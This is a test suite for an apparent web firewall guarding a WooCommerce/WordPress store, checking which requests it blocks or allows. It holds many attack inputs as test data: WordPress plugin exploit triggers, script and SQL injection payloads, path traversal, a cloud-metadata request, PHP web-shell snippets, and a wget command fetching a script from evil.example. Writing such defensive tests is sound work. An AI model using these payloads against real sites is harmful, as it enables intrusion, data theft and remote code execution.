/** Requests that must never reach WooCommerce */
import { describe, expect, it } from 'vitest';
import { randomBytes } from './support/forms.js';
import { AJAX, CUSTOMER, MEMBER, expectPass, expectStop, log, send, wordpress } from './support/store.js';

const EXPLOIT = 'fusion_get_widget_markup';
const FEEDBACK = '/wp-json/contact-form-7/v1/contact-forms/5/feedback';
const MADE_UP_LOGIN = 'Basic ' + btoa('a:b');

describe('known holes in plugins', () => {
  it.each([
    ['Avada Builder code execution', AJAX, { form: { action: EXPLOIT, nonce: 'x' }, headers: CUSTOMER }],
    ['the same in the address', `${AJAX}?action=${EXPLOIT}`, {}],
    ['the same with capitals and a space', AJAX, { form: { action: ' Fusion_Get_Widget_Markup' }, headers: CUSTOMER }],
    ['the same in an upload form', AJAX, { files: [['action', EXPLOIT]], headers: CUSTOMER }],
    [
      'the same after a large file',
      AJAX,
      {
        files: [
          ['f', randomBytes(3e6), 'a.jpg'],
          ['action', EXPLOIT],
        ],
        headers: CUSTOMER,
      },
    ],
    [
      'the same behind a harmless action in the address',
      `${AJAX}?action=heartbeat`,
      { form: { action: EXPLOIT }, headers: CUSTOMER },
    ],
    ['the same behind a path that ends in .css', `${AJAX}/x.css?action=${EXPLOIT}`, {}],
    ['the same on the domain without www', AJAX, { form: { action: EXPLOIT }, host: 'https://example.com' }],
    [
      'the same with a payment result address',
      `${AJAX}?wc-api=WC_Gateway_2c2p`,
      { form: { action: EXPLOIT }, headers: CUSTOMER },
    ],
    [
      'Avada Builder request forgery',
      AJAX,
      {
        form: { action: 'fusion_form_submit_form_to_url', fusionAction: 'http://169.254.169.254/' },
        headers: CUSTOMER,
      },
    ],
    [
      'Avada Builder render logic',
      AJAX,
      { form: { action: 'x', content: '[fusion_toc render_logics="W3s="]' }, headers: CUSTOMER },
    ],
    ['Avada Builder render logic as a field', AJAX, { form: { render_logics: 'W10=' }, headers: CUSTOMER }],
    ['Popup Builder script', '/', { form: { 'sgpb-is-preview': '0', 'sgpb-WillOpen': 'alert(1)' }, headers: CUSTOMER }],
    [
      'Popup Builder script through a payment result address',
      '/?wc-api=WC_Gateway_2c2p',
      { form: { 'sgpb-ShouldOpen': 'alert(1)' } },
    ],
    [
      'CFDB7 file deletion',
      FEEDBACK,
      {
        files: [
          ['your-name', 'x'],
          ['attackcfdb7_file', 'x'],
        ],
        headers: CUSTOMER,
      },
    ],
    ['Slider Revolution', AJAX, { form: { action: 'revslider_show_image', img: 'x' }, headers: CUSTOMER }],
    ['Slider Revolution through the REST API', '/wp-json/sliderrevolution/sliders', { json: { id: 1 } }],
    ['the same, written differently', '/index.php/wp-json/%73liderrevolution/sliders/1', {}],
    ['Duplicator', `${AJAX}?action=duplicator_download&file=x`, {}],
    [
      'login header that All-in-One WP Migration would save',
      AJAX,
      { form: { action: 'x' }, headers: { ...CUSTOMER, authorization: MADE_UP_LOGIN } },
    ],
    [
      'the same through the other address',
      '/wp-admin/admin-post.php',
      { headers: { authorization: MADE_UP_LOGIN.toLowerCase() } },
    ],
    [
      'unsigned command for All-In-One Security',
      '/',
      { form: { udrpc_message: 'x', format: '1', key_name: 'x' }, headers: CUSTOMER },
    ],
  ])('%s', async (_, path, options) => {
    await expectStop('plugin-exploit', path, options);
  });
});

describe('Avada', () => {
  it.each([
    'get_shortcode_render',
    'fusion_app_save_post_content',
    'fusion_builder_save_layout',
    'fusion_reset_all_caches',
    'fusion_form_export',
    'fusionredux_p',
    'fusion-icons-uploader-action',
    'avada_reset_all_caches',
    'awb_studio_import_media',
    'awb_save_toc_tree',
    'get_fusion_post_cards',
    'ajax_dynamic_data_default_callback',
    'ajax_acf_get_field',
    'custom_option_import',
    'fusion_login_nonce_x',
  ])('keeps customers with a login away from the editor: %s', async (action) => {
    await expectStop('plugin-exploit', AJAX, { form: { action, content: 'x' }, headers: MEMBER });
    await expectStop('plugin-exploit', `${AJAX}?action=fusion_login_nonce`, { form: { action }, headers: MEMBER });
  });

  it.each([
    'fusion_login_nonce',
    'fusion_form_submit_ajax',
    'fusion_form_submit_form_to_email',
    'fusion_form_update_view',
    'fusion_quick_view_load',
    'fusion_cache_map',
    'awb_instagram_get_data',
    'awb_stripe_button_submit',
    'avada_set_ajax_post_views',
    'live_search_retrieve_posts',
    'get_shortcode_ajax', // of another plugin
    'paymentajax',
  ])('lets visitors use its pages: %s', async (action) => {
    await expectPass(AJAX, { form: { action, id: '5' }, headers: CUSTOMER });
  });

  it.each([
    '{action_hook,action_name:wp_scheduled_delete}',
    '{ action , wp_scheduled_delete }',
    'Ann {user_meta,user_id:1,field:billing_email}',
    '{shortcode,x}',
    '{post_custom_field,x}',
    '{acf_text,field:x}',
    '{woo_order_billing_phone,order_id:5}',
    '&#123;action_hook,x&#125;',
  ])('never runs what a visitor writes in a form: %s', async (text) => {
    const formData = new URLSearchParams({ name: text, message: 'hello' }).toString();
    await expectStop('plugin-exploit', AJAX, {
      form: { action: 'fusion_form_submit_ajax', formData },
      headers: CUSTOMER,
    });
    await expectStop('plugin-exploit', AJAX, {
      form: { action: 'awb_instagram_get_data', 'args[link_target]': text },
      headers: CUSTOMER,
    });
  });
});

describe('shortcodes', () => {
  it.each([
    '[acf field="user_email" post_id="user_1"]',
    '[acf field=user_email post_id=user_1]',
    "x [wpcode id='5']",
    '[contact-form-7 id="5" title="x"]',
    '[user_list role=administrator]',
    '[embed width="1"]http://192.0.2.1/[/embed]',
    '&#91;fusion_text a="1"&#93;',
  ])('never run what a visitor sends: %s', async (text) => {
    await expectStop('plugin-exploit', '/?type=x&recaptcha_error=' + encodeURIComponent(text));
    await expectStop('plugin-exploit', AJAX, { form: { action: 'x', content: text }, headers: CUSTOMER });
  });

  it('may be part of a product that a stock system sends', async () => {
    const headers = { authorization: MADE_UP_LOGIN };
    await expectPass('/wp-json/wc/v3/products/5', { json: { description: '[gallery ids="1,2"]' }, headers });
  });
});

describe('mails that the store has sent', () => {
  const MAIL = 'page=postman_email_log&view=log&log_id=1';

  it.each([
    ['on the home page', '/?' + MAIL],
    ['in wp-admin', '/wp-admin/admin.php?' + MAIL],
    ['through a background request', `${AJAX}?action=x&${MAIL}`],
    ['with encoded letters', '/?%70age=%2570ostman_email_log&view=log&log%5Fid=1'],
    ['with a space before the name', '/?+page=postman_email_log&view=log&log_id=1'],
    ['behind another page', '/shop/?page=2&' + MAIL],
  ])('are private: %s', async (_, path) => {
    await expectStop('plugin-exploit', path);
    await expectStop('plugin-exploit', path, { headers: MEMBER });
  });

  it('have a list that staff can open from a bookmark, because WordPress asks for a login there', async () => {
    await expectPass('/wp-admin/admin.php?page=postman_email_log', { headers: { 'sec-fetch-site': 'none' } });
  });
});

describe('ways around WordPress permissions', () => {
  it.each([
    ['REST API through a form', 'rest-route', '/shop/', { form: { rest_route: '/wp/v2/users' }, headers: CUSTOMER }],
    ['REST API with a dot', 'rest-route', '/', { form: 'rest.route=/wp/v2/users', headers: CUSTOMER }],
    ['REST API with an open bracket', 'rest-route', '/', { form: 'rest%5Broute=/wp/v2/users', headers: CUSTOMER }],
    [
      'REST API with a hidden end of the name',
      'rest-route',
      '/',
      { form: 'rest_route%00x=/wp/v2/users', headers: CUSTOMER },
    ],
    ['REST API with an encoded letter', 'rest-route', '/?%72est_route=/wp/v2/users', {}],
    ['REST API behind the name of a static file', 'rest-route', '/x.css?%72est_route=/wp/v2/users', {}],
    [
      'REST API in JSON next to an empty value',
      'rest-route',
      '/',
      { json: { a: null, rest_route: '/wp/v2/users' }, headers: CUSTOMER },
    ],
    [
      'REST API with a made-up login header',
      'rest-route',
      '/wp-json/wp/v2/x',
      { form: { rest_route: '/wc/store/batch' }, headers: { authorization: 'x' } },
    ],
    ['many calls in one', 'rest-route', '/wp-json/batch/v1', { json: { requests: [{ path: '/wp/v2/posts' }] } }],
    ['many calls in one, WordPress in a folder', 'rest-route', '/blog/wp-json/batch/v1/', { json: {} }],
    ['many calls in one, written differently', 'rest-route', '/index.php/wp-json/%62atch/v1', { json: {} }],
    [
      'sign-up as administrator',
      'staff-role',
      '/my-account/',
      { form: { email: 'a@b.com', wp_user_role: 'administrator' }, headers: CUSTOMER },
    ],
    [
      'sign-up with a role in a list',
      'staff-role',
      '/my-account/',
      { form: { 'user[role]': 'shop_manager' }, headers: CUSTOMER },
    ],
    [
      'sign-up with capabilities',
      'staff-role',
      '/my-account/',
      { form: { 'wp_capabilities[administrator]': '1' }, headers: CUSTOMER },
    ],
    ['names of accounts by number', 'user-scan', '/?author=1', {}],
    ['names of accounts by number, with an encoded letter', 'user-scan', '/?%61uthor=1', {}],
    ['names of accounts by number, as a list', 'user-scan', '/shop/?author[]=2', {}],
    ['names of accounts by number, behind the address of wp-admin', 'user-scan', '/wp-admin/x/?author=1', {}],
    ['names of accounts through the REST API', 'user-scan', '/wp-json/wp/v2/users', {}],
    [
      'names of accounts with a made-up login header',
      'user-scan',
      '/wp-json/wp/v2/users?per_page=100&context=edit',
      { headers: { authorization: MADE_UP_LOGIN } },
    ],
    ['names of accounts through an encoded address', 'user-scan', '/%77p-json/wp/v2/users/1', {}],
    [
      'login through a payment result address',
      'payment-result-misuse',
      '/?wc-api=WC_Gateway_2c2p',
      { form: { username: 'a', 'woocommerce-login-nonce': 'x' } },
    ],
  ])('%s', async (_, rule, path, options) => {
    await expectStop(rule, path, options);
  });
});

describe('attack text', () => {
  it.each([
    ['script-injection', '<script src=//evil></script>'],
    ['script-injection', '<svg/onload=alert(1)>'],
    ['script-injection', '<img src=x onerror=alert(1)>'],
    ['script-injection', '<img/src=x/onerror=alert(1)>'],
    ['script-injection', '<img src="x"onerror=alert(1)>'],
    ['script-injection', '<div onsomethingnew=x()>'],
    ['script-injection', `<div ${'x '.repeat(300)}onwheel=(alert)(1)>`],
    ['script-injection', '<div x="<" onwebkitanimationiteration=x()>'],
    ['script-injection', '" autofocus onfocus=x() x="'],
    ['script-injection', "' onkeydown = `x`"],
    ['script-injection', '<a href="javascript:x()">'],
    ['script-injection', '<a href="data:text/html;base64,PHN2Zz4=">'],
    ['script-injection', '<!DOCTYPE a [<!ENTITY b SYSTEM "https://evil.example/">]>'],
    ['script-injection', "'-alert(1)-'"],
    ['script-injection', "';confirm('x')//"],
    ['script-injection', 'x=document.cookie'],
    ['script-injection', '<a href="java\n\n\tscript:x()">'],
    ['script-injection', '<a href="jav&#x61;script&#0000058;x()">'],
    ['script-injection', '<a href="java&Tab;script&colon;x()">'],
    ['script-injection', '{"a":"\\u003Cscript\\u003E"}'],
    ['script-injection', '\\x3cscript\\x3e'],
    ['script-injection', '&lt;script&gt;'],
    ['script-injection', '%3Cscript%3E'],
    ['script-injection', '%253Cscript%253E'],
    ['script-injection', '%FF%3Cscript%3E'],
    ['script-injection', '<scr\0ipt>'],
    ['sql-injection', "1' UNION ALL SELECT user_pass FROM wp_users-- -"],
    ['sql-injection', '1/**/union/**/select/**/1'],
    ['sql-injection', `1 union/*${'\n'.repeat(300)}*/select 1`],
    ['sql-injection', '1 union#x\nselect 1'],
    ['sql-injection', '1 union--\nselect 1'],
    ['sql-injection', `1 union${' '.repeat(300)}select 1`],
    ['sql-injection', '1 /*!50000union*/ /*!50000select*/ 1'],
    ['sql-injection', '1 /*!union/**/select*/ 1'],
    ['sql-injection', 'x union distinct(select 1)'],
    ['sql-injection', '1 and (select 1 from dual)'],
    ['sql-injection', '1-(select(1))'],
    ['sql-injection', '1 and (select user_pass from wp_users limit 1)'],
    ['sql-injection', '1 in (select a from{x `shop`.`my_usermeta`})'],
    ['sql-injection', '1 and sleep(5)'],
    ['sql-injection', '1 and sleep(if(1,5,0))'],
    ['sql-injection', '1 and sleep (5)'],
    ['sql-injection', '1 and length(database())>5'],
    ['sql-injection', '1 and @@version>5'],
    ['sql-injection', 'extractvalue(1,2)'],
    ['sql-injection', 'x from information_schema.tables'],
    ['sql-injection', '1; drop table a'],
    ['sql-injection', "1' OR '1'='1"],
    ['sql-injection', '1" or 1=1 -- '],
    ['sql-injection', "x') OR ('a'='a"],
    ['sql-injection', "x'||'a'='a"],
    ['sql-injection', "x'/**/or/**/not/**/a=a"],
    ['sql-injection', '1 or 1=1'],
    ['sql-injection', '1) and 5043=5043'],
    ['sql-injection', "' or ''='"],
    ['sql-injection', "x' or true-- -"],
    ['sql-injection', "x') order by 5#"],
    ['sql-injection', '1 order by 5-- -'],
    ['path-traversal', '../../wp-load.php'],
    ['path-traversal', '..\\..\\boot.ini'],
    ['path-traversal', '....//....//x'],
    ['path-traversal', '/etc/passwd'],
    ['path-traversal', '/proc/self/environ'],
    ['path-traversal', '/var/log/nginx/access.log'],
    ['path-traversal', 'uploads/.htaccess'],
    ['path-traversal', 'php://filter/x'],
    ['path-traversal', 'compress.zlib://x'],
    ['internal-address', 'http://169.254.169.254/latest/meta-data/'],
    ['internal-address', 'http://[::ffff:a9fe:a9fe]/'],
    ['internal-address', 'http://2852039166/'],
    ['php-code', '<?php echo 1;'],
    ['php-code', '<?= 1 ?>'],
    ['php-code', 'shell_exec("id")'],
    ['php-code', 'eval($_POST[1])'],
    ['php-code', 'system($_GET[1])'],
    ['php-code', "system/**/('id')"],
    ['php-code', "system ('id');"],
    ['php-code', 'exec(chr(105))'],
    ['php-code', '; wget -q http://evil.example/x.sh'],
    ['object-injection', 'O:8:"stdClass":1:{s:1:"a";i:1;}'],
    ['object-injection', '{"a":"O:8:\\"stdClass\\":0:{}"}'],
    ['object-injection', btoa('O:8:"stdClass":0:{}')],
    ['object-injection', btoa('O:12:"SomeOldClass":0:{}')],
  ])('%s: %s', async (rule, text) => {
    await expectStop(rule, '/', { form: { q: text }, headers: CUSTOMER });
    await expectStop(rule, '/?s=' + encodeURIComponent(text));
  });

  it.each([
    ['in JSON', '/wp-json/x/v1/y', { json: { a: { b: ['<script>1</script>'] } }, headers: CUSTOMER }],
    [
      'in JSON with a misleading type',
      '/wp-json/x/v1/y',
      { raw: '{"a":"<script>"}', type: 'application/json; x-www-form-urlencoded', headers: CUSTOMER },
    ],
    ['in broken JSON', '/wp-json/x/v1/y', { raw: '{"a":"<script>"', type: 'application/json', headers: CUSTOMER }],
    [
      'in a form with files',
      '/wp-admin/admin-post.php',
      {
        files: [
          ['action', 'seed_confirm'],
          ['name', '<script>'],
        ],
        headers: CUSTOMER,
      },
    ],
    ['in a request with another method', '/wp-json/x/v1/y', { method: 'OPTIONS', json: { a: '<script>' } }],
    [
      'in JSON with a made-up login header',
      '/wp-json/wc-other/v1/y',
      { json: { a: '<script>' }, headers: { authorization: 'x' } },
    ],
    [
      'in a request that only the web server may send',
      '/wp-json/wp-toolkit/api/v1/features/virtual-patches',
      { json: { match: '<script' }, ip: '198.51.100.7' },
    ],
  ])('%s', async (_, path, options) => {
    await expectStop('script-injection', path, options);
  });

  it.each([
    ['name of a field', { form: '%3Cscript%3E=1' }],
    ['key of a list', { form: 'a[1+union+select+1]=1' }],
    ['name in a form with files', { files: [['<script>', '1']] }],
    ['name of a file field', { files: [['<script>', 'x', 'a.jpg']] }],
    ['name of a file', { files: [['slip', 'x', '<img src=x onerror=alert(1)>.jpg']] }],
    ['encoded name of a file', { files: [['slip', 'x', '%3Cscript%3E.jpg']] }],
    ['folder in the name of a file', { files: [['slip', 'x', '../../a.jpg']] }],
    ['key in JSON', { json: { list: [{ '<script>': { a: 1 } }] } }],
    ['JSON sent as a form', { form: '{"a":"\' or 1=1"}' }],
    ['list in JSON sent as a form', { form: ' ["\\u003cscript\\u003e"]' }],
  ])('is found in an unusual place: %s', async (_, options) => {
    const { rule } = await send('/', { ...options, headers: CUSTOMER });
    expect(rule).toMatch(/-injection$|^path-traversal$/);
    expect(wordpress.requests).toEqual([]);
  });

  it.each(['/?a[%3Cscript%3E]=1', '/wp-json/x/v1/item/%3Cscript%3E', '/shop/%3Cscript%3E/'])(
    'is found in the address: %s',
    async (path) => {
      await expectStop('script-injection', path);
    },
  );

  it.each([
    ['sql-injection', "1' UNION SELECT user FROM wp_users"],
    ['script-injection', '<img src=x onerror=x()>'],
    ['object-injection', 'O:8:"stdClass":1:{s:1:"a";i:1;}'],
    ['php-code', '<?php system($_GET[1]); ?>'],
  ])('is found in a form inside of a field, where + is a space: %s', async (rule, text) => {
    const formData = new URLSearchParams({ name: 'Ann Lee', message: text }).toString();
    const form = { action: 'fusion_form_submit_ajax', formData };
    await expectStop(rule, AJAX, { form, headers: CUSTOMER });
    await expectStop(rule, AJAX, { files: Object.entries(form), headers: CUSTOMER });
  });

  it.each([
    ['tags', '<a '.repeat(50000)],
    ['spaces', "'" + ' '.repeat(240000) + 'x'],
    ['comments', 'union' + '/*'.repeat(60000)],
    ['comments with an end', '/*!'.repeat(15000) + '/*'.repeat(30000) + '*/'],
    ['comment lines', '#'.repeat(50000) + '\n' + '--'.repeat(50000)],
    ['quotes', "' or ".repeat(35000)],
    ['words', '"or ' + 'a'.repeat(240000)],
    ['numbers', 'or ' + '1'.repeat(240000)],
    ['an open tag', '<' + ' '.repeat(240000)],
    ['spaces inside a word', 'j' + '\n'.repeat(80000)],
    ['brackets', 'union' + '('.repeat(80000)],
    ['encoding', '%2527'.repeat(35000)],
    ['entities', '&lt'.repeat(50000)],
    ['shortcodes', '[ab '.repeat(40000)],
    ['a shortcode with many signs', '[ab ' + '= '.repeat(60000)],
    ['a long name of a shortcode', '[' + '_'.repeat(240000)],
    ['a shortcode with spaces', '[a_b' + ' '.repeat(240000)],
    ['a token with spaces', '{' + ' '.repeat(240000)],
    ['a long name of a token', '{acf_' + 'a'.repeat(240000)],
    ['a form inside of a field', 'a=' + '+'.repeat(80000)],
  ])('text made to slow down the search does not: %s', { timeout: 5000 }, async (_, text) => {
    await expectPass('/', { form: { a: text }, headers: CUSTOMER });
  });

  it('JSON with very many levels does not break the search', { timeout: 5000 }, async () => {
    const levels = 100_000;
    const raw = '['.repeat(levels) + ']'.repeat(levels);
    await expectPass('/', { raw, type: 'application/json', headers: CUSTOMER });
    await expectStop('script-injection', '/', { raw: raw + '<script>', type: 'application/json', headers: CUSTOMER });
  });
});

describe('uploads', () => {
  it.each([
    'shell.php',
    'shell.php.jpg',
    'shell.php;.jpg',
    'shell.php .jpg',
    'shell%2Ephp%00.jpg',
    'shell.PhP7',
    'image.svg',
    'page.html',
    'note.docx',
    'noextension',
    '.user.ini',
  ])('%s is refused', async (name) => {
    const { text } = await expectStop('upload-type', AJAX, { files: [['file', 'content', name]], headers: CUSTOMER });
    expect(text).toContain('Please attach an image or PDF.');
  });

  it.each(['photo.JPG', 'slip.pdf', 'image.webp', 'IMG_1.HEIC'])('%s is accepted', async (name) => {
    await expectPass(AJAX, { files: [['file', 'content', name]], headers: CUSTOMER });
  });
});

describe('size limits', () => {
  const LARGEST_FORM = 256 * 1024;

  it('accepts a form of exactly the largest size, and refuses one byte more', async () => {
    await expectPass('/', { form: 'a=' + 'x'.repeat(LARGEST_FORM - 2), headers: CUSTOMER });
    await expectStop('too-large', '/', { form: 'a=' + 'x'.repeat(LARGEST_FORM - 1), headers: CUSTOMER });
  });

  it('does the same when the size is hidden', async () => {
    await expectPass('/', { form: 'a=' + 'x'.repeat(LARGEST_FORM - 2), headers: CUSTOMER, hideSize: true });
    await expectStop('too-large', '/', {
      form: 'a=' + 'x'.repeat(LARGEST_FORM - 1),
      headers: CUSTOMER,
      hideSize: true,
    });
  });

  it('does the same for text next to a file', async () => {
    await expectPass('/', { files: [['a', 'x'.repeat(LARGEST_FORM)]], headers: CUSTOMER });
    await expectStop('too-large', '/', { files: [['a', 'x'.repeat(LARGEST_FORM + 1)]], headers: CUSTOMER });
  });

  it('refuses a file above 10 MB and says so', async () => {
    const { status, text } = await expectStop('too-large', '/', {
      files: [['a', randomBytes(11 * 1048576), 'a.jpg']],
      headers: CUSTOMER,
    });
    expect(status).toBe(413);
    expect(text).toContain('Please use a file under 10 MB.');
  });

  it.each([
    ['form', (count) => ({ form: Array(count).fill('a=1').join('&') })],
    ['JSON', (count) => ({ json: Array(count).fill(1) })],
    ['form with files', (count) => ({ files: Array(count).fill(['a', '1']) })],
  ])('accepts 2,000 fields in a %s, and refuses one more', async (_, build) => {
    await expectPass('/', { ...build(2000), headers: CUSTOMER });
    await expectStop('too-many-fields', '/', { ...build(2001), headers: CUSTOMER });
  });

  it('does the same for an address', async () => {
    await expectPass('/?' + Array(2000).fill('a').join('&'));
    await expectStop('too-many-fields', '/?' + Array(2001).fill('a').join('&'));
  });
});

describe('forms with a hidden size', () => {
  it('a normal form passes unchanged', async () => {
    await expectPass('/', { form: 'a=1&b=2', headers: CUSTOMER, hideSize: true });
  });

  it('a large file passes unchanged', async () => {
    await expectPass('/', { files: [['f', randomBytes(700000), 'a.jpg']], headers: CUSTOMER, hideSize: true });
  });

  it('an empty form passes', async () => {
    await expectPass('/', { raw: '', type: 'text/plain', headers: CUSTOMER, hideSize: true });
  });

  it('an attack is stopped', async () => {
    await expectStop('rest-route', '/', { form: 'rest_route=/wp/v2/users', headers: CUSTOMER, hideSize: true });
  });
});

describe('log', () => {
  it('says what was stopped, without the text itself', async () => {
    const form = { note: '<script>secret</script>', action: 'save_note' };
    await expectStop('script-injection', AJAX, { form, headers: CUSTOMER, country: 'RU' });
    expect(log.warnings).toEqual([
      {
        message: 'blocked: script-injection www.example.com',
        guard: 'blocked',
        rule: 'script-injection',
        field: 'note',
        action: 'save_note',
        host: 'www.example.com',
        path: AJAX,
        method: 'POST',
        country: 'RU',
        asn: 1,
        ray: 'abc123-BKK',
      },
    ]);
  });

  it('names the shop action, but not when it could be anything else', async () => {
    await expectStop('script-injection', '/?wc-ajax=get_x&s=%3Cscript%3E');
    await expectStop('script-injection', '/?action=%3Cscript%3E');
    expect(log.warnings.map(({ action }) => action)).toEqual(['get_x', undefined]);
  });
});
